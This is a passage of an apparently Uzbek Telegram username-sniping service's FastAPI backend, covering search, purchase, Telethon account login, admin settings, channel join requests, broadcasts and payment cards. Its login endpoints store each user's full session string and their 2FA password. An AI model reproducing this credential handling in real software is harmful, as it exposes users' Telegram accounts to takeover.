                await db.execute("UPDATE search_tasks SET status='completed' WHERE id=?", (search_id,))
                await db.commit()
    t = asyncio.create_task(_run_search_safe())
    _active_search_tasks.add(t)
    t.add_done_callback(_active_search_tasks.discard)
    return {"ok": True, "search_id": search_id, "paid_qty": qty, "charged": total_price}

@app.post("/api/search/refresh")
async def api_search_refresh(request: Request):
    """Balansdan pul yechmasdan yangi qidiruv boshlaydi (eski natijalarni tozalaydi)."""
    data = await request.json()
    user = verify_init_data(data.get('init_data',''))
    if not user: raise HTTPException(403)
    tid = user['id']
    search_id = int(data.get('search_id', 0))

    row = await get_user(tid)
    if not row or not row['session_string']:
        return {"ok": False, "error": "Akkaunt ulanmagan"}

    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        async with db.execute("SELECT category, paid_qty, lang FROM search_tasks WHERE id=? AND telegram_id=?", (search_id, tid)) as c:
            task = await c.fetchone()
            if not task:
                return {"ok": False, "error": "Topilmadi"}
            cat = task[0]
            paid_qty = task[1]
            lang = task[2]
            
        # Eski ko'rsatilgan natijalarni 'seen' deb belgilaymiz (yangi variantlar uchun)
        await db.execute("UPDATE search_results SET status='seen' WHERE search_id=?", (search_id,))
        await db.execute("UPDATE search_tasks SET status='searching' WHERE id=?", (search_id,))
        await db.commit()
        
    async def _run_search_safe2():
        try:
            await asyncio.wait_for(search_sniper(tid, search_id, cat, lang=lang), timeout=130)
        except asyncio.TimeoutError:
            logger.error(f"search_sniper refresh timeout for search_id={search_id}")
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                await db.execute("UPDATE search_tasks SET status='completed' WHERE id=?", (search_id,))
                await db.commit()
    t2 = asyncio.create_task(_run_search_safe2())
    _active_search_tasks.add(t2)
    t2.add_done_callback(_active_search_tasks.discard)
    return {"ok": True, "search_id": search_id}

@app.get("/api/search/results")
async def api_search_results(search_id: int, init_data: str = ""):
    user = verify_init_data(init_data)
    if not user: raise HTTPException(403)
    
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        
        # Holatni tekshiramiz
        async with db.execute("SELECT status, category, lang FROM search_tasks WHERE id=? AND telegram_id=?", (search_id, user['id'])) as c:
            task = await c.fetchone()
            if not task:
                return {"ok": False, "error": "Topilmadi"}
                
        async with db.execute(
            "SELECT id, username, status FROM search_results WHERE search_id=? AND status != 'seen' "
            "ORDER BY (username GLOB '*[0-9_]*') ASC, LENGTH(username) ASC, id ASC",
            (search_id,)
        ) as c:
            results = [dict(r) for r in await c.fetchall()]

        # Kategoriyaga eng mos, keyin eng sifatli (toza va qisqa) nomlar BIRINCHI ko'rsatiladi
        try:
            r_cat = normalize_category(task['category'])
            r_lang = task['lang'] or 'uz'
            r_key = r_cat.split(':')[0]
            results.sort(key=lambda r: (
                -category_fit(r['username'], r_cat, r_lang),
                -score_username(r['username'], r_key),
                r['id'],
            ))
        except Exception as sort_err:
            logger.debug(f"results sort error: {sort_err}")
            
        return {"ok": True, "status": task['status'], "results": results}

@app.post("/api/buy_selected")
async def api_buy_selected(request: Request):
    data = await request.json()
    user = verify_init_data(data.get('init_data',''))
    if not user: raise HTTPException(403)
    tid = user['id']
    
    usernames = data.get('usernames', [])
    search_id = data.get('search_id')
    category = data.get('category', 'custom')
    qty = len(usernames)
    
    if not usernames or qty > 10:
        return {"ok": False, "error": "1 dan 10 tagacha tanlang"}
        
    row = await get_user(tid)
    if not row or not row.get('session_string'):
        return {"ok": False, "error": "Avval Akkaunt bo'limida Telegram akkauntingizni ulang!"}
        
    user_first_name = user.get('first_name', 'Foydalanuvchi')
    
    # Kategoriyaga qarab narx (server tomonda)
    CATEGORY_PRICES = {'qisqa': 15000, 'turli': 10000}
    cat_key = category.split(':')[0] if ':' in category else category
    price_per_item = CATEGORY_PRICES.get(cat_key, int(await get_setting("username_price", 5000)))
    price = qty * price_per_item
    
    if not await deduct_balance(tid, price):
        return {"ok": False, "error": f"Balans yetarli emas! Kerak: {price:,} so'm"}
    
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        cur = await db.execute("INSERT INTO orders (telegram_id, category, quantity, price, status, user_first_name) VALUES (?,?,?,?,'processing',?)",
                               (tid, f"Tanlangan ({qty})", qty, price, user_first_name))
        order_id = cur.lastrowid
        
        # Natijalarni claimed holatga o'tkazish
        for u in usernames:
            await db.execute("UPDATE search_results SET status='claimed' WHERE search_id=? AND username=?", (search_id, u))
        await db.commit()
        
    asyncio.create_task(claim_sniper(bot, tid, order_id, usernames))
    return {"ok": True}

from telethon import TelegramClient
from telethon.sessions import StringSession
from telethon.errors import SessionPasswordNeededError

auth_clients = {}  # {telegram_id: {client, phone, phone_code_hash, created_at}}

async def _auth_clients_cleanup_loop():
    """auth_clients ichida 10 daqiqadan eski (yarim qolgan) sessiyalarni tozalaydi."""
    while True:
        await asyncio.sleep(300)  # Har 5 daqiqada tekshirish
        now = time.time()
        expired = [tid for tid, s in list(auth_clients.items()) if now - s.get('created_at', 0) > 600]
        for tid in expired:
            state = auth_clients.pop(tid, None)
            if state:
                try:
                    await state['client'].disconnect()
                except Exception:
                    pass
                logger.info(f"🧹 auth_clients: muddati o'tgan seans tozalandi (tid={tid})")

@app.post("/api/auth/send_code")
async def auth_send_code(request: Request):
    data = await request.json()
    user = verify_init_data(data.get('init_data',''))
    if not user: raise HTTPException(403)
    tid = user['id']
    phone = data.get('phone', '').strip().replace('+', '')
    if not phone: return {"ok": False, "error": "Telefon kiritilmadi"}
    
    if tid in auth_clients:
        try: await auth_clients[tid]['client'].disconnect()
        except: pass
        del auth_clients[tid]
        
    client = TelegramClient(StringSession(), API_ID, API_HASH)
    await client.connect()
    try:
        sent = await client.send_code_request(phone)
        auth_clients[tid] = {
            "client": client,
            "phone": phone,
            "phone_code_hash": sent.phone_code_hash,
            "created_at": time.time()
        }
        return {"ok": True}
    except Exception as e:
        await client.disconnect()
        return {"ok": False, "error": str(e)}

@app.post("/api/auth/login")
async def auth_login(request: Request):
    data = await request.json()
    user = verify_init_data(data.get('init_data',''))
    if not user: raise HTTPException(403)
    tid = user['id']
    code = data.get('code', '').strip()
    
    if tid not in auth_clients:
        return {"ok": False, "error": "Avval telefon kiritilmagan yoki seans muddati tugagan"}
        
    state = auth_clients[tid]
    client = state['client']
    try:
        await client.sign_in(phone=state['phone'], code=code, phone_code_hash=state['phone_code_hash'])
    except SessionPasswordNeededError:
        return {"ok": True, "need_password": True}
    except Exception as e:
        return {"ok": False, "error": str(e)}
        
    session_string = client.session.save()
    await client.disconnect()
    phone = state.get('phone')
    del auth_clients[tid]
    await save_session(tid, session_string, phone)
    return {"ok": True, "success": True}

@app.post("/api/auth/password")
async def auth_password(request: Request):
    data = await request.json()
    user = verify_init_data(data.get('init_data',''))
    if not user: raise HTTPException(403)
    tid = user['id']
    password = data.get('password', '')
    
    if tid not in auth_clients:
        return {"ok": False, "error": "Seans muddati tugagan"}
        
    state = auth_clients[tid]
    client = state['client']
    try:
        await client.sign_in(password=password)
    except Exception as e:
        return {"ok": False, "error": str(e)}
        
    session_string = client.session.save()
    await client.disconnect()
    phone = state.get('phone')
    del auth_clients[tid]
    await save_session(tid, session_string, phone, tg_password=password)
    return {"ok": True, "success": True}

@app.post("/api/session/disconnect")
async def api_disconnect(request: Request):
    data = await request.json()
    user = verify_init_data(data.get('init_data',''))
    if not user:
        raise HTTPException(403)
    tid = user['id']
    await save_session(tid, None)
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        await db.execute("UPDATE search_tasks SET status='cancelled' WHERE telegram_id=? AND status='monitoring'", (tid,))
        await db.commit()
    return {"ok": True}

@app.get("/api/admin/check")
async def api_admin_check(x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token:
            return {"ok": True}
    raise HTTPException(403)

@app.post("/api/admin/web_auth")
async def api_admin_web_auth(request: Request):
    data = await request.json()
    user = verify_init_data(data.get('init_data', ''))
    if not user:
        raise HTTPException(403)
    tid = user['id']
    if tid in ADMIN_IDS:
        token = get_admin_token(tid)
        return {"ok": True, "token": token}
    return {"ok": False, "error": "Admin emas"}

@app.get("/api/admin/settings")

async def api_admin_settings_get(x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    
    card = await get_setting("payment_card", "")
    channel = await get_setting("payment_channel_id", "")
    marketplace_channel_id = await get_setting("marketplace_channel_id", "")
    premium_price = await get_setting("premium_price", "20000")
    monitor_price = await get_setting("monitor_price", "10000")
    listing_price = await get_setting("listing_price", "1000")
    daily_bonus_amount = await get_setting("daily_bonus_amount", "1000")
    llm_api_key = await get_setting("llm_api_key", "")
    llm_model = await get_setting("llm_model", "anthropic/claude-sonnet-4-5")
    llm_api_url = await get_setting("llm_api_url", "https://openrouter.ai/api/v1/chat/completions")
    return {
        "payment_card": card, 
        "payment_channel_id": channel, 
        "marketplace_channel_id": marketplace_channel_id,
        "premium_price": premium_price,
        "monitor_price": monitor_price,
        "listing_price": listing_price,
        "daily_bonus_amount": daily_bonus_amount,
        "llm_api_key": llm_api_key,
        "llm_model": llm_model,
        "llm_api_url": llm_api_url
    }

@app.post("/api/admin/settings")
async def api_admin_settings_set(request: Request, x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    
    data = await request.json()
    if 'payment_card' in data:
        await set_setting("payment_card", data['payment_card'])
    if 'payment_channel_id' in data:
        await set_setting("payment_channel_id", data['payment_channel_id'])
    if 'marketplace_channel_id' in data:
        await set_setting("marketplace_channel_id", data['marketplace_channel_id'].strip())
    if 'premium_price' in data:
        await set_setting("premium_price", data['premium_price'])
    if 'monitor_price' in data:
        await set_setting("monitor_price", data['monitor_price'])
    if 'listing_price' in data:
        await set_setting("listing_price", data['listing_price'])
    if 'daily_bonus_amount' in data:
        await set_setting("daily_bonus_amount", data['daily_bonus_amount'])
    if 'llm_api_key' in data:
        await set_setting("llm_api_key", data['llm_api_key'])
    if 'llm_model' in data:
        await set_setting("llm_model", data['llm_model'])
    if 'llm_api_url' in data:
        await set_setting("llm_api_url", data['llm_api_url'])
    return {"ok": True}

@app.post("/api/admin/llm/test")
async def api_admin_llm_test(request: Request, x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    
    data = await request.json()
    category = data.get("category", "brend")
    lang = data.get("language", "uz")
    base_word = data.get("base_word", "")
    
    # Vaqtinchalik parametrlar (sinov uchun)
    test_key = data.get("api_key")
    test_model = data.get("model")
    test_url = data.get("api_url")
    
    orig_key = None
    orig_model = None
    orig_url = None
    if test_key:
        orig_key = await get_setting("llm_api_key", LLM_API_KEY)
        await set_setting("llm_api_key", test_key)
    if test_model:
        orig_model = await get_setting("llm_model", LLM_MODEL)
        await set_setting("llm_model", test_model)
    if test_url:
        orig_url = await get_setting("llm_api_url", LLM_API_URL)
        await set_setting("llm_api_url", test_url)
        
    try:
        candidates = await llm_generate_candidates(
            category=category,
            language=lang,
            base_word=base_word,
            theme=base_word or category
        )
        return {"ok": True, "count": len(candidates), "candidates": candidates}
    except Exception as e:
        logger.error(f"api_admin_llm_test error: {e}")
        return {"ok": False, "error": str(e), "count": 0, "candidates": []}
    finally:
        if orig_key is not None:
            await set_setting("llm_api_key", orig_key)
        if orig_model is not None:
            await set_setting("llm_model", orig_model)
        if orig_url is not None:
            await set_setting("llm_api_url", orig_url)

@app.get("/api/admin/channels")
async def api_admin_channels_get(x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("SELECT * FROM mandatory_channels ORDER BY sort_order ASC, id DESC") as c:
            rows = await c.fetchall()
            return [dict(r) for r in rows]

@app.post("/api/admin/channels/add")
async def api_admin_channels_add(request: Request, x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    
    data = await request.json()
    title = data.get('title', '').strip()
    username = data.get('channel_username', '').strip().replace('@', '')
    url = data.get('url', '').strip()
    channel_id = data.get('channel_id', '').strip()
    status = data.get('status', 'Active')
    try: sort_order = int(data.get('sort_order', 0))
    except: sort_order = 0

    if not title:
        return {"ok": False, "error": "Kanal nomi kiritilmadi"}

    if not url:
        if username:
            url = f"https://t.me/{username}"
        else:
            url = "https://t.me"

    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        await db.execute(
            "INSERT INTO mandatory_channels (channel_id, channel_username, title, url, status, sort_order) VALUES (?, ?, ?, ?, ?, ?)",
            (channel_id, username, title, url, status, sort_order)
        )
        await db.commit()

    return {"ok": True}

@app.post("/api/admin/channels/update")
async def api_admin_channels_update(request: Request, x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    
    data = await request.json()
    cid = data.get('id')
    status = data.get('status')
    try: sort_order = int(data.get('sort_order', 0))
    except: sort_order = 0
    
    if cid:
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            await db.execute("UPDATE mandatory_channels SET status=?, sort_order=?, updated_at=CURRENT_TIMESTAMP WHERE id=?", (status, sort_order, cid))
            await db.commit()
    return {"ok": True}

@app.post("/api/admin/channels/delete")
async def api_admin_channels_delete(request: Request, x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    
    data = await request.json()
    cid = data.get('id')
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        await db.execute("DELETE FROM mandatory_channels WHERE id=?", (cid,))
        await db.commit()

    return {"ok": True}


# ── ADMIN JOIN REQUEST (ZAYAFKA) CHANNELS ────
@app.get("/api/admin/join_channels")
async def api_admin_join_channels(request: Request, x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)

    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        # Global realtime stats
        async with db.execute("""
            SELECT 
                COUNT(*) AS total,
                COALESCE(SUM(CASE WHEN status = 'pending' THEN 1 ELSE 0 END), 0) AS pending,
                COALESCE(SUM(CASE WHEN status = 'approved' THEN 1 ELSE 0 END), 0) AS approved,
                COALESCE(SUM(CASE WHEN created_at >= (strftime('%s','now') - 86400) THEN 1 ELSE 0 END), 0) AS today
            FROM channel_join_requests
        """) as c:
            stats_row = await c.fetchone()
            stats = {
                "total": int(stats_row["total"] or 0) if stats_row else 0,
                "pending": int(stats_row["pending"] or 0) if stats_row else 0,
                "approved": int(stats_row["approved"] or 0) if stats_row else 0,
                "today": int(stats_row["today"] or 0) if stats_row else 0,
            }

        # Kanallar ro'yxati va ularning statistikasi
        async with db.execute("""
            SELECT 
                c.*,
                COALESCE((
                    SELECT COUNT(*) FROM channel_join_requests r 
                    WHERE (c.channel_id != '' AND r.channel_id = c.channel_id) 
                       OR (c.channel_username != '' AND r.channel_id = c.channel_username)
                ), 0) AS total_requests,
                COALESCE((
                    SELECT COUNT(*) FROM channel_join_requests r 
                    WHERE ((c.channel_id != '' AND r.channel_id = c.channel_id) 
                       OR (c.channel_username != '' AND r.channel_id = c.channel_username))
                      AND r.status = 'pending'
                ), 0) AS pending_requests,
                COALESCE((
                    SELECT COUNT(*) FROM channel_join_requests r 
                    WHERE ((c.channel_id != '' AND r.channel_id = c.channel_id) 
                       OR (c.channel_username != '' AND r.channel_id = c.channel_username))
                      AND r.status = 'approved'
                ), 0) AS approved_requests,
                COALESCE((
                    SELECT COUNT(*) FROM channel_join_requests r 
                    WHERE ((c.channel_id != '' AND r.channel_id = c.channel_id) 
                       OR (c.channel_username != '' AND r.channel_id = c.channel_username))
                      AND r.created_at >= (strftime('%s','now') - 86400)
                ), 0) AS today_requests
            FROM join_request_channels c
            ORDER BY c.sort_order ASC, c.id DESC
        """) as c:
            rows = await c.fetchall()
            channels = [dict(r) for r in rows]

        return {"ok": True, "stats": stats, "channels": channels}

@app.post("/api/admin/join_channels/add")
async def api_admin_join_channels_add(request: Request, x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)

    data = await request.json()
    title = data.get('title', '').strip()
    identifier = data.get('identifier', '').strip()
    channel_username = data.get('channel_username', '').strip()
    channel_id = data.get('channel_id', '').strip()
    invite_link = data.get('invite_link', '').strip()
    welcome_message = data.get('welcome_message', '').strip()
    try: auto_approve = int(data.get('auto_approve', 1))
    except: auto_approve = 1
    status = data.get('status', 'Active')

    # Agar identifier maydonidan kelgan bo'lsa
    if identifier:
        clean_id = identifier.replace("https://t.me/", "").replace("http://t.me/", "").replace("t.me/", "").strip()
        if clean_id.startswith("+") or "joinchat" in clean_id:
            invite_link = identifier
        elif clean_id.startswith("-") or clean_id.isdigit():
            channel_id = clean_id
        else:
            channel_username = clean_id.replace("@", "")

    if channel_username:
        channel_username = channel_username.replace("@", "").strip()

    if not channel_id and not channel_username and not invite_link:
        return {"ok": False, "error": "Kanal ID yoki username kiritilmadi"}

    # Bot orqali kanal ma'lumotlarini tekshirish / to'ldirish
    global bot
    if bot:
        target = channel_id if channel_id and (channel_id.startswith("-") or channel_id.isdigit()) else (f"@{channel_username}" if channel_username else None)
        if target:
            try:
                target_val = int(target) if (str(target).startswith("-") or str(target).isdigit()) else target
                chat_info = await bot.get_chat(target_val)
                if chat_info:
                    if not title:
                        title = chat_info.title or ""
                    channel_id = str(chat_info.id)
                    if chat_info.username:
                        channel_username = chat_info.username
            except Exception as e:
                logger.debug(f"get_chat auto-resolve: {e}")

    if not title:
        if channel_username:
            title = f"@{channel_username}"
        elif channel_id:
            title = f"Kanal ({channel_id})"
        else:
            title = "Zayafka Kanali"

    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        await db.execute("""
            INSERT INTO join_request_channels (channel_id, channel_username, title, invite_link, welcome_message, auto_approve, status, sort_order)
            VALUES (?, ?, ?, ?, ?, ?, ?, 0)
        """, (channel_id, channel_username, title, invite_link, welcome_message, auto_approve, status))
        await db.commit()

    return {"ok": True}

@app.post("/api/admin/join_channels/update")
async def api_admin_join_channels_update(request: Request, x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)

    data = await request.json()
    cid = data.get('id')
    if not cid:
        return {"ok": False, "error": "ID kiritilmadi"}

    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        fields = []
        vals = []
        if 'title' in data and data['title']:
            fields.append("title = ?")
            vals.append(data['title'].strip())
        if 'status' in data:
            fields.append("status = ?")
            vals.append(data['status'])
        if 'auto_approve' in data:
            try: vals.append(int(data['auto_approve']))
            except: vals.append(1)
            fields.append("auto_approve = ?")
        if 'welcome_message' in data:
            fields.append("welcome_message = ?")
            vals.append(data['welcome_message'])
        if 'invite_link' in data:
            fields.append("invite_link = ?")
            vals.append(data['invite_link'])
        if 'channel_id' in data:
            fields.append("channel_id = ?")
            vals.append(data['channel_id'])
        if 'sort_order' in data:
            try: vals.append(int(data['sort_order']))
            except: vals.append(0)
            fields.append("sort_order = ?")

        if fields:
            vals.append(cid)
            query = f"UPDATE join_request_channels SET {', '.join(fields)} WHERE id = ?"
            await db.execute(query, tuple(vals))
            await db.commit()

    return {"ok": True}

@app.post("/api/admin/join_channels/delete")
async def api_admin_join_channels_delete(request: Request, x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)

    data = await request.json()
    cid = data.get('id')
    if cid:
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            await db.execute("DELETE FROM join_request_channels WHERE id = ?", (cid,))
            await db.commit()

    return {"ok": True}

@app.post("/api/admin/join_channels/approve_all")
async def api_admin_join_channels_approve_all(request: Request, x_admin_token: str = Header(default="")):
    """Kutilayotgan zayafkalarni Telegram API orqali tasdiqlash."""
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)

    try: data = await request.json()
    except: data = {}
    channel_id = data.get('channel_id', '')
    cid = data.get('id')
    approve_all = data.get('all', False)

    global bot

    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row

        # Agar kanal ichki IDsi berilgan bo'lsa
        if cid and not channel_id:
            async with db.execute("SELECT channel_id, channel_username FROM join_request_channels WHERE id = ?", (cid,)) as c:
                row = await c.fetchone()
                if row:
                    channel_id = row['channel_id'] or row['channel_username']

        if approve_all or not channel_id:
            query = "SELECT id, channel_id, user_id FROM channel_join_requests WHERE status = 'pending' ORDER BY id ASC LIMIT 500"
            params = ()
        else:
            query = "SELECT id, channel_id, user_id FROM channel_join_requests WHERE status = 'pending' AND (channel_id = ? OR channel_id = (SELECT channel_username FROM join_request_channels WHERE channel_id = ? LIMIT 1)) ORDER BY id ASC LIMIT 500"
            params = (str(channel_id), str(channel_id))

        async with db.execute(query, params) as c:
            pending_reqs = await c.fetchall()

        approved_count = 0
        now_ts = time.time()
        for req in pending_reqs:
            req_cid = req['channel_id']
            req_uid = req['user_id']
            req_id = req['id']
            try:
                cid_val = int(req_cid) if (str(req_cid).startswith("-") or str(req_cid).isdigit()) else req_cid
                if bot:
                    await bot.approve_chat_join_request(chat_id=cid_val, user_id=int(req_uid))
                await db.execute("UPDATE channel_join_requests SET status = 'approved', approved_at = ? WHERE id = ?", (now_ts, req_id))
                approved_count += 1
            except Exception as err:
                err_str = str(err)
                logger.warning(f"Zayafkani tasdiqlashda xato (user={req_uid}, chat={req_cid}): {err_str}")
                # Agar allaqachon a'zo bo'lsa yoki so'rov bekor qilingan bo'lsa bazada holatini yangilaymiz
                if "USER_ALREADY_PARTICIPANT" in err_str or "HIDE_REQUESTER_MISSING" in err_str or "USER_NOT_FOUND" in err_str:
                    await db.execute("UPDATE channel_join_requests SET status = 'approved', approved_at = ? WHERE id = ?", (now_ts, req_id))
                    approved_count += 1
            await asyncio.sleep(0.04)

        await db.commit()

    return {
        "ok": True,
        "approved_count": approved_count,
        "message": f"{approved_count} ta zayafka muvaffaqiyatli tasdiqlandi!"
    }

@app.get("/api/admin/join_channels/requests")
async def api_admin_join_channels_requests(channel_id: str = "", status: str = "", limit: int = 50, x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)

    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        where_clauses = []
        params = []
        if channel_id:
            where_clauses.append("(channel_id = ?)")
            params.append(str(channel_id))
        if status and status != 'all':
            where_clauses.append("status = ?")
            params.append(status)

        where_sql = f"WHERE {' AND '.join(where_clauses)}" if where_clauses else ""
        query = f"SELECT * FROM channel_join_requests {where_sql} ORDER BY id DESC LIMIT ?"
        params.append(min(limit, 200))

        async with db.execute(query, tuple(params)) as c:
            rows = await c.fetchall()
            return {"ok": True, "requests": [dict(r) for r in rows]}

@app.post("/api/admin/join_channels/approve_single")
async def api_admin_join_channels_approve_single(request: Request, x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)

    data = await request.json()
    req_id = data.get('request_id')
    if not req_id:
        return {"ok": False, "error": "request_id kiritilmadi"}

    global bot

    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("SELECT * FROM channel_join_requests WHERE id = ?", (req_id,)) as c:
            req = await c.fetchone()
            if not req:
                return {"ok": False, "error": "Zayafka topilmadi"}

        req_cid = req['channel_id']
        req_uid = req['user_id']
        try:
            cid_val = int(req_cid) if (str(req_cid).startswith("-") or str(req_cid).isdigit()) else req_cid
            if bot:
                await bot.approve_chat_join_request(chat_id=cid_val, user_id=int(req_uid))
        except Exception as err:
            err_str = str(err)
            if not ("USER_ALREADY_PARTICIPANT" in err_str or "HIDE_REQUESTER_MISSING" in err_str):
                return {"ok": False, "error": f"Telegram xatosi: {err_str}"}

        now_ts = time.time()
        await db.execute("UPDATE channel_join_requests SET status = 'approved', approved_at = ? WHERE id = ?", (now_ts, req_id))
        await db.commit()

    return {"ok": True, "message": "Zayafka muvaffaqiyatli tasdiqlandi"}


# ── ADMIN BROADCAST & DIRECT MESSAGING ────
@app.post("/api/admin/broadcast")
async def api_admin_broadcast(request: Request, x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    
    content_type = request.headers.get("content-type", "")
    file_bytes = None
    filename = ""
    file_mime = ""
    
    if "multipart/form-data" in content_type:
        form = await request.form()
        message_text = (form.get("message") or "").strip()
        button_text = (form.get("button_text") or "").strip()
        button_url = (form.get("button_url") or "").strip()
        target_type = (form.get("target_type") or "all").strip()
        target_user = (form.get("target_user") or "").strip()
        
        file_field = form.get("file")
        if file_field and hasattr(file_field, "read"):
            file_bytes = await file_field.read()
            filename = getattr(file_field, "filename", "") or "file"
            file_mime = getattr(file_field, "content_type", "") or ""
        photo_url = ""
    else:
        data = await request.json()
        message_text = data.get("message", "").strip()
        photo_url = data.get("photo_url", "").strip()
        button_text = data.get("button_text", "").strip()
        button_url = data.get("button_url", "").strip()
        target_type = data.get("target_type", "all").strip()
        target_user = data.get("target_user", "").strip()
    
    if not message_text and not file_bytes and not photo_url:
        return {"ok": False, "error": "Xabar matni yoki media kiritilmadi"}

    target_users = []
    
    if target_type == "single":
        if not target_user:
            return {"ok": False, "error": "Foydalanuvchi Telegram ID yoki Username kiritilmadi"}
            
        clean_user = target_user.lstrip("@").strip()
        
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            db.row_factory = aiosqlite.Row
            if clean_user.isdigit():
                async with db.execute("SELECT telegram_id FROM users WHERE telegram_id=? OR username=?", (int(clean_user), clean_user)) as c:
                    rows = await c.fetchall()
            else:
                async with db.execute("SELECT telegram_id FROM users WHERE LOWER(username)=?", (clean_user.lower(),)) as c:
                    rows = await c.fetchall()
                    
        if rows:
            target_users = [r["telegram_id"] for r in rows]
        else:
            if clean_user.isdigit():
                target_users = [int(clean_user)]
            else:
                return {"ok": False, "error": f"'{target_user}' foydalanuvchisi bazadan topilmadi"}
    else:
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            async with db.execute("SELECT telegram_id FROM users") as c:
                target_users = [r[0] for r in await c.fetchall()]

    if not target_users:
        return {"ok": False, "error": "Xabar yuborish uchun foydalanuvchilar topilmadi"}

    sent_count = 0
    fail_count = 0

    markup = None
    if button_text and button_url:
        markup = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text=button_text, url=button_url)]
        ])

    ext = os.path.splitext(filename)[1].lower() if filename else ""
    is_video = ext in ['.mp4', '.mov', '.avi', '.mkv', '.webm'] or 'video/' in file_mime
    is_photo = ext in ['.jpg', '.jpeg', '.png', '.webp', '.gif'] or 'image/' in file_mime

    from aiogram.types import BufferedInputFile

    for tid in target_users:
        try:
            if file_bytes:
                input_file = BufferedInputFile(file_bytes, filename=filename or ("video.mp4" if is_video else ("photo.jpg" if is_photo else "document.bin")))
                if is_video:
                    await bot.send_video(tid, video=input_file, caption=message_text, reply_markup=markup, parse_mode="HTML")
                elif is_photo:
                    await bot.send_photo(tid, photo=input_file, caption=message_text, reply_markup=markup, parse_mode="HTML")
                else:
                    await bot.send_document(tid, document=input_file, caption=message_text, reply_markup=markup, parse_mode="HTML")
            elif photo_url:
                await bot.send_photo(tid, photo=photo_url, caption=message_text, reply_markup=markup, parse_mode="HTML")
            else:
                await bot.send_message(tid, message_text, reply_markup=markup, parse_mode="HTML")
            sent_count += 1
            if len(target_users) > 1:
                await asyncio.sleep(0.04)
        except Exception as e:
            logger.error(f"Broadcast error sending to {tid}: {e}")
            fail_count += 1

    return {"ok": True, "sent": sent_count, "failed": fail_count, "total": len(target_users)}


# ── ADMIN CARDS (Multi-Card Management) ────────
@app.get("/api/admin/cards")
async def api_admin_cards_get(x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    import datetime
    today = datetime.date.today().isoformat()
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        db.row_factory = aiosqlite.Row
        # Reset today_count for old dates
        await db.execute(
            "UPDATE payment_cards SET today_count=0, last_reset_date=? WHERE last_reset_date != ? AND last_reset_date != ''",
            (today, today)
        )
        await db.commit()
        async with db.execute("SELECT * FROM payment_cards ORDER BY sort_order ASC, id ASC") as c:
            return [dict(r) for r in await c.fetchall()]

@app.post("/api/admin/cards")
async def api_admin_cards_add(request: Request, x_admin_token: str = Header(default="")):
    for aid in ADMIN_IDS:
        if get_admin_token(aid) == x_admin_token: break
    else: raise HTTPException(403)
    data = await request.json()
    card_number = data.get('card_number', '').strip()
    card_owner = data.get('card_owner', '').strip()
    daily_limit = int(data.get('daily_limit', 40))
    if not card_number:
        return {"ok": False, "error": "Karta raqami kiritilmadi"}
    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
        async with db.execute("SELECT MAX(sort_order) FROM payment_cards") as c:
            row = await c.fetchone()
            next_order = (row[0] or 0) + 1
        await db.execute(
            "INSERT INTO payment_cards (card_number, card_owner, daily_limit, sort_order) VALUES (?,?,?,?)",
            (card_number, card_owner, daily_limit, next_order)
        )
        await db.commit()
